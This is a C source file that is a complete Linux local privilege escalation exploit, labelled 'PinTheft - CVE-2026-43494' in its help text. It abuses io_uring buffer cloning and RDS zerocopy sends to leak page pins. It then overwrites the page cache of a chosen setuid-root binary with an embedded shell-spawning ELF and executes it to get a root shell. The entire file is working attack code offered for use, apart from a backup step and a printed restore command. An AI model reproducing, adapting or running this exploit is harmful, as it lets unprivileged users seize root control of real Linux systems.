#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#include <arpa/inet.h>
#include <linux/io_uring.h>
#include <linux/rds.h>
#include <netinet/in.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>

#define PAGE_SIZE 4096
#define PIN_BIAS 1024
#define PORT_BASE 20000
#define MAX_RETRIES 5
#define DRAIN_COUNT 256

static const uint8_t SHELL_ELF[131] = {
    0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x03, 0x00, 0x3e, 0x00, 0x01, 0x00, 0x00, 0x00, 0x68, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x38, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x38, 0x00, 0x01, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, 0x83, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x83, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x31, 0xff, 0xb0, 0x69, 0x0f, 0x05, 0x48, 0x8d,
    0x3d, 0xdb, 0xff, 0xff, 0xff, 0x6a, 0x00, 0x57, 0x48, 0x89, 0xe6, 0x31, 0xd2, 0x31, 0xc0, 0xb0,
    0x3b, 0x0f, 0x05,
};

static const char *SUID_DIRS[] = {
    "/usr/bin",
    "/bin",
    "/usr/sbin",
    "/sbin",
    "/usr/local/bin",
    "/usr/local/sbin",
    NULL,
};

static int VERBOSE = 0;

#define SAY(prefix, ...)                      \
    do {                                      \
        fprintf(stderr, "%s ", prefix);       \
        fprintf(stderr, __VA_ARGS__);         \
        fputc('\n', stderr);                  \
    } while (0)

#define DBG(...)                              \
    do {                                      \
        if (VERBOSE) {                        \
            SAY("    ", __VA_ARGS__);         \
        }                                     \
    } while (0)

struct uring {
    int fd;
    void *sq_ring;
    void *cq_ring;
    struct io_uring_sqe *sqes;
    uint32_t *sq_tail;
    uint32_t *sq_array;
    uint32_t *cq_head;
    uint32_t *cq_tail;
    uint32_t *cq_mask;
    struct io_uring_cqe *cqes;
    size_t sq_ring_sz;
    size_t cq_ring_sz;
    size_t sqes_sz;
};

static void one(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) < 0) {
        perror("sched_setaffinity");
        exit(1);
    }
}

static const char *two(void)
{
    static char found[256][512];
    static dev_t devs[256];
    static ino_t inos[256];
    int count = 0;

    for (int i = 0; SUID_DIRS[i]; i++) {
        DIR *dir = opendir(SUID_DIRS[i]);
        if (!dir) {
            continue;
        }
        struct dirent *ent;
        while ((ent = readdir(dir)) != NULL && count < 256) {
            char path[512];
            snprintf(path, sizeof(path), "%s/%s", SUID_DIRS[i], ent->d_name);
            struct stat st;
            if (stat(path, &st) < 0 || !S_ISREG(st.st_mode) ||
                !(st.st_mode & S_ISUID) || st.st_uid != 0 ||
                access(path, R_OK) < 0) {
                continue;
            }
            int seen = 0;
            for (int j = 0; j < count; j++) {
                if (devs[j] == st.st_dev && inos[j] == st.st_ino) {
                    seen = 1;
                    break;
                }
            }
            if (!seen) {
                strcpy(found[count], path);
                devs[count] = st.st_dev;
                inos[count] = st.st_ino;
                count++;
            }
        }
        closedir(dir);
    }

    for (int i = 1; i < count; i++) {
        char key[512];
        strcpy(key, found[i]);
        int j = i - 1;
        while (j >= 0 && strcmp(found[j], key) > 0) {
            strcpy(found[j + 1], found[j]);
            j--;
        }
        strcpy(found[j + 1], key);
    }

    if (count == 0) {
        return NULL;
    }

    SAY("[*]", "suid-root binaries:");
    for (int i = 0; i < count; i++) {
        fprintf(stderr, "  [%d] %s\n", i + 1, found[i]);
    }
    fprintf(stderr, "choose target: ");
    fflush(stderr);

    char line[64];
    if (!fgets(line, sizeof(line), stdin)) {
        return NULL;
    }
    int choice = atoi(line);
    if (choice < 1 || choice > count) {
        SAY("[-]", "invalid choice");
        return NULL;
    }
    return strdup(found[choice - 1]);
}

static int three(const char *path)
{
    const char *name = strrchr(path, '/');
    name = name ? name + 1 : path;

    char backup[256];
    snprintf(backup, sizeof(backup), "/tmp/.backup_%s_%d", name, getpid());

    int src = open(path, O_RDONLY);
    if (src < 0) {
        perror("open src");
        return -1;
    }

    int dst = open(backup, O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (dst < 0) {
        perror("open dst");
        close(src);
        return -1;
    }

    char chunk[PAGE_SIZE];
    ssize_t n;
    while ((n = read(src, chunk, sizeof(chunk))) > 0) {
        if (write(dst, chunk, n) != n) {
            perror("write");
            close(src);
            close(dst);
            return -1;
        }
    }

    close(src);
    close(dst);
    SAY("[+]", "backup: %s", backup);
    return 0;
}

static int four(void *page_addr, int port)
{
    int fd = socket(AF_RDS, SOCK_SEQPACKET, 0);
    if (fd < 0) {
        return -1;
    }

    int opt = 1;
    setsockopt(fd, SOL_SOCKET, SO_ZEROCOPY, &opt, sizeof(opt));

    int sndbuf = 2 * PAGE_SIZE * 4;
    setsockopt(fd, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    opt = RDS_TRANS_TCP;
    setsockopt(fd, SOL_RDS, SO_RDS_TRANSPORT, &opt, sizeof(opt));

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_addr.s_addr = htonl(INADDR_LOOPBACK),
        .sin_port = htons(port),
    };
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        close(fd);
        return -1;
    }

    addr.sin_port = htons(port + 1);
    struct iovec iov = {page_addr, 2 * PAGE_SIZE};

    char control[CMSG_SPACE(sizeof(uint32_t))];
    memset(control, 0, sizeof(control));
    struct cmsghdr *cm = (struct cmsghdr *)control;
    cm->cmsg_level = SOL_RDS;
    cm->cmsg_type = RDS_CMSG_ZCOPY_COOKIE;
    cm->cmsg_len = CMSG_LEN(sizeof(uint32_t));

    struct msghdr msg = {
        .msg_name = &addr,
        .msg_namelen = sizeof(addr),
        .msg_iov = &iov,
        .msg_iovlen = 1,
        .msg_control = control,
        .msg_controllen = sizeof(control),
    };

    sendmsg(fd, &msg, MSG_ZEROCOPY | MSG_DONTWAIT);
    close(fd);
    return 0;
}

static void five(struct uring *r)
{
    memset(r, 0, sizeof(*r));
    r->fd = -1;
    r->sq_ring = MAP_FAILED;
    r->cq_ring = MAP_FAILED;
    r->sqes = MAP_FAILED;
}

static int six(struct uring *r, unsigned entries)
{
    struct io_uring_params p;
    memset(&p, 0, sizeof(p));

    r->fd = syscall(__NR_io_uring_setup, entries, &p);
    if (r->fd < 0) {
        perror("io_uring_setup");
        return -1;
    }

    r->sq_ring_sz = p.sq_off.array + p.sq_entries * sizeof(uint32_t);
    r->cq_ring_sz = p.cq_off.cqes + p.cq_entries * sizeof(struct io_uring_cqe);
    r->sqes_sz = p.sq_entries * sizeof(struct io_uring_sqe);

    r->sq_ring = mmap(NULL, r->sq_ring_sz, PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE, r->fd, IORING_OFF_SQ_RING);
    r->cq_ring = mmap(NULL, r->cq_ring_sz, PROT_READ | PROT_WRITE,
                      MAP_SHARED | MAP_POPULATE, r->fd, IORING_OFF_CQ_RING);
    r->sqes = mmap(NULL, r->sqes_sz, PROT_READ | PROT_WRITE,
                   MAP_SHARED | MAP_POPULATE, r->fd, IORING_OFF_SQES);
    if (r->sq_ring == MAP_FAILED || r->cq_ring == MAP_FAILED ||
        r->sqes == MAP_FAILED) {
        perror("mmap ring");
        return -1;
    }

    r->sq_tail = r->sq_ring + p.sq_off.tail;
    r->sq_array = r->sq_ring + p.sq_off.array;
    r->cq_head = r->cq_ring + p.cq_off.head;
    r->cq_tail = r->cq_ring + p.cq_off.tail;
    r->cq_mask = r->cq_ring + p.cq_off.ring_mask;
    r->cqes = r->cq_ring + p.cq_off.cqes;
    return 0;
}

static int seven(struct uring *r, void *buf, size_t len)
{
    struct iovec iov = {.iov_base = buf, .iov_len = len};
    int ret = syscall(__NR_io_uring_register, r->fd, IORING_REGISTER_BUFFERS,
                      &iov, 1);
    if (ret < 0) {
        perror("io_uring_register buffers");
        return -1;
    }
    return 0;
}

static int eight(struct uring *dst, struct uring *src)
{
    struct io_uring_clone_buffers arg;
    memset(&arg, 0, sizeof(arg));
    arg.src_fd = src->fd;

    int ret = syscall(__NR_io_uring_register, dst->fd,
                      IORING_REGISTER_CLONE_BUFFERS, &arg, 1);
    if (ret < 0) {
        perror("io_uring clone buffers");
        return -1;
    }
    return 0;
}

static pid_t nine(int ring2_fd)
{
    pid_t pid = fork();
    if (pid != 0) {
        return pid;
    }

    fcntl(ring2_fd, F_SETFD, 0);
    for (int fd = 0; fd < 1024; fd++) {
        if (fd != ring2_fd) {
            close(fd);
        }
    }

    open("/dev/null", O_RDONLY);
    open("/dev/null", O_WRONLY);
    open("/dev/null", O_WRONLY);
    execl("/bin/sleep", "sleep", "99999", (char *)NULL);
    _exit(0);
}

static int ten(struct uring *r, int file_fd, void *buf, uint32_t len)
{
    uint32_t tail = *r->sq_tail;
    uint32_t idx = tail & *r->cq_mask;

    struct io_uring_sqe sqe = {
        .opcode = IORING_OP_READ_FIXED,
        .fd = file_fd,
        .addr = (uint64_t)(unsigned long)buf,
        .len = len,
        .user_data = 0x1234,
    };
    r->sqes[idx] = sqe;
    r->sq_array[idx] = idx;
    __atomic_store_n(r->sq_tail, tail + 1, __ATOMIC_RELEASE);

    return syscall(__NR_io_uring_enter, r->fd, 1, 1, IORING_ENTER_GETEVENTS,
                   NULL, (size_t)0);
}

static int eleven(struct uring *r, int32_t *res_out)
{
    uint32_t head = *r->cq_head;
    uint32_t tail;

    for (int i = 0; i < 1000; i++) {
        tail = __atomic_load_n(r->cq_tail, __ATOMIC_ACQUIRE);
        if (head != tail) {
            break;
        }
        usleep(1000);
    }

    tail = __atomic_load_n(r->cq_tail, __ATOMIC_ACQUIRE);
    if (head == tail) {
        SAY("[-]", "CQ timeout");
        return -1;
    }

    uint32_t idx = head & *r->cq_mask;
    *res_out = r->cqes[idx].res;
    __atomic_store_n(r->cq_head, head + 1, __ATOMIC_RELEASE);
    return 0;
}

static void twelve(struct uring *r)
{
    if (r->sq_ring != MAP_FAILED) {
        munmap(r->sq_ring, r->sq_ring_sz);
    }
    if (r->cq_ring != MAP_FAILED) {
        munmap(r->cq_ring, r->cq_ring_sz);
    }
    if (r->sqes != MAP_FAILED) {
        munmap(r->sqes, r->sqes_sz);
    }
    if (r->fd >= 0) {
        close(r->fd);
    }
    five(r);
}

static int thirteen(void)
{
    char path[] = "/tmp/.payload_XXXXXX";
    int fd = mkstemp(path);
    if (fd < 0) {
        perror("mkstemp");
        return -1;
    }
    unlink(path);

    uint8_t page[PAGE_SIZE] = {0};
    memcpy(page, SHELL_ELF, sizeof(SHELL_ELF));
    if (write(fd, page, PAGE_SIZE) != PAGE_SIZE) {
        perror("write payload");
        close(fd);
        return -1;
    }
    return fd;
}

static int fourteen(const char *path)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        perror("open for fadvise");
        return -1;
    }
    int rc = posix_fadvise(fd, 0, PAGE_SIZE, POSIX_FADV_DONTNEED);
    close(fd);
    return rc;
}

static int fifteen(const char *target, pid_t *daemon_out)
{
    void *buf = mmap(NULL, 2 * PAGE_SIZE, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (buf == MAP_FAILED) {
        perror("mmap buf");
        return -1;
    }

    struct uring ring, ring2;
    five(&ring);
    five(&ring2);

    int mapped = 1;
    int ndrain = 0;

    if (mprotect((char *)buf + PAGE_SIZE, PAGE_SIZE, PROT_NONE) < 0) {
        perror("mprotect guard");
        goto done;
    }
    memset(buf, 'A', PAGE_SIZE);

    if (six(&ring, 4) < 0 || seven(&ring, buf, PAGE_SIZE) < 0) {
        goto done;
    }
    SAY("[+]", "fixed buffer registered (+%d FOLL_PIN refs)", PIN_BIAS);

    if (six(&ring2, 1) < 0 || eight(&ring2, &ring) < 0) {
        goto done;
    }

    pid_t daemon = nine(ring2.fd);
    twelve(&ring2);
    if (daemon < 0) {
        goto done;
    }
    *daemon_out = daemon;
    DBG("daemon pid=%d holds cloned buffer", daemon);

    SAY("[*]", "stealing %d references...", PIN_BIAS);
    int stolen = 0;
    for (int i = 0; i < PIN_BIAS; i++) {
        if (four(buf, PORT_BASE + i * 2) == 0) {
            stolen++;
            if (stolen % 256 == 0) {
                DBG("stolen %d/%d", stolen, PIN_BIAS);
            }
        }
    }
    SAY("[+]", "stole %d/%d references", stolen, PIN_BIAS);
    if (stolen < PIN_BIAS - 10) {
        SAY("[-]", "too few stolen refs (is rds/rds_tcp available?)");
        goto done;
    }

    if (fourteen(target) < 0) {
        goto done;
    }

    void *drain[DRAIN_COUNT];
    for (int i = 0; i < DRAIN_COUNT; i++) {
        drain[i] = mmap(NULL, PAGE_SIZE, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
        if (drain[i] != MAP_FAILED) {
            ndrain++;
        }
    }

    if (munmap(buf, PAGE_SIZE) < 0) {
        perror("munmap buf");
        goto done;
    }
    mapped = 0;

    uint8_t discard[PAGE_SIZE];
    int tfd = open(target, O_RDONLY);
    if (tfd < 0) {
        perror("open target");
        goto done;
    }
    if (pread(tfd, discard, PAGE_SIZE, 0) < 0) {
        perror("pread target");
        close(tfd);
        goto done;
    }
    close(tfd);

    for (int i = 0; i < ndrain; i++) {
        munmap(drain[i], PAGE_SIZE);
    }
    ndrain = 0;

    int payload_fd = thirteen();
    if (payload_fd < 0) {
        goto done;
    }

    SAY("[*]", "submitting IORING_OP_READ_FIXED...");
    int32_t cqe_res;
    if (ten(&ring, payload_fd, buf, PAGE_SIZE) < 0 ||
        eleven(&ring, &cqe_res) < 0) {
        close(payload_fd);
        goto done;
    }
    close(payload_fd);

    if (cqe_res < 0) {
        SAY("[-]", "READ_FIXED: %s", strerror(-cqe_res));
        goto done;
    }
    SAY("[+]", "READ_FIXED wrote %d bytes", cqe_res);

    tfd = open(target, O_RDONLY);
    if (tfd < 0) {
        perror("open target for verify");
        goto done;
    }
    uint8_t check[sizeof(SHELL_ELF)];
    if (pread(tfd, check, sizeof(check), 0) != (ssize_t)sizeof(check)) {
        perror("pread verify");
        close(tfd);
        goto done;
    }
    close(tfd);

    if (memcmp(check, SHELL_ELF, sizeof(SHELL_ELF)) != 0) {
        SAY("[-]", "verification failed - page cache was not overwritten");
        goto done;
    }
    SAY("[+]", "page cache overwritten with %zu-byte ELF", sizeof(SHELL_ELF));

    twelve(&ring);
    const char *base = strrchr(target, '/');
    base = base ? base + 1 : target;
    fprintf(stderr,
            "\n=== RESTORE: sudo cp /tmp/.backup_%s_%d %s && sudo chmod u+s "
            "%s ===\n",
            base, getpid(), target, target);
    fflush(stderr);

    for (int fd = 3; fd < 1024; fd++) {
        close(fd);
    }
    execl(target, target, (char *)NULL);
    perror("execl");

done:
    for (int i = 0; i < ndrain; i++) {
        munmap(drain[i], PAGE_SIZE);
    }
    twelve(&ring2);
    twelve(&ring);
    if (mapped) {
        munmap(buf, 2 * PAGE_SIZE);
    }
    return -1;
}

int main(int argc, char **argv)
{
    const char *target = NULL;

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "-v") || !strcmp(argv[i], "--verbose")) {
            VERBOSE = 1;
        } else if (!strcmp(argv[i], "-t") || !strcmp(argv[i], "--target")) {
            if (i + 1 < argc) {
                target = argv[++i];
            }
        } else if (!strcmp(argv[i], "-h") || !strcmp(argv[i], "--help")) {
            fprintf(stderr,
                    "usage: %s [-v] [-t TARGET] [TARGET]\n"
                    "PinTheft - CVE-2026-43494\n",
                    argv[0]);
            return 0;
        } else if (!target) {
            target = argv[i];
        }
    }

    one(0);
    if (!target) {
        target = two();
    }
    if (!target) {
        SAY("[-]", "no suid-root target found");
        return 1;
    }
    SAY("[+]", "target: %s", target);

    if (three(target) < 0) {
        SAY("[-]", "backup failed, aborting");
        return 1;
    }

    pid_t daemons[MAX_RETRIES];
    int ndaemons = 0;

    for (int attempt = 0; attempt < MAX_RETRIES; attempt++) {
        SAY("[*]", "attempt %d/%d", attempt + 1, MAX_RETRIES);
        pid_t daemon = 0;
        int rc = fifteen(target, &daemon);
        if (daemon > 0) {
            daemons[ndaemons++] = daemon;
        }
        if (rc == 0) {
            return 0;
        }
        sleep(1);
    }

    for (int i = 0; i < ndaemons; i++) {
        kill(daemons[i], SIGKILL);
        waitpid(daemons[i], NULL, 0);
    }
    SAY("[-]", "all %d attempts failed", MAX_RETRIES);
    return 1;
}
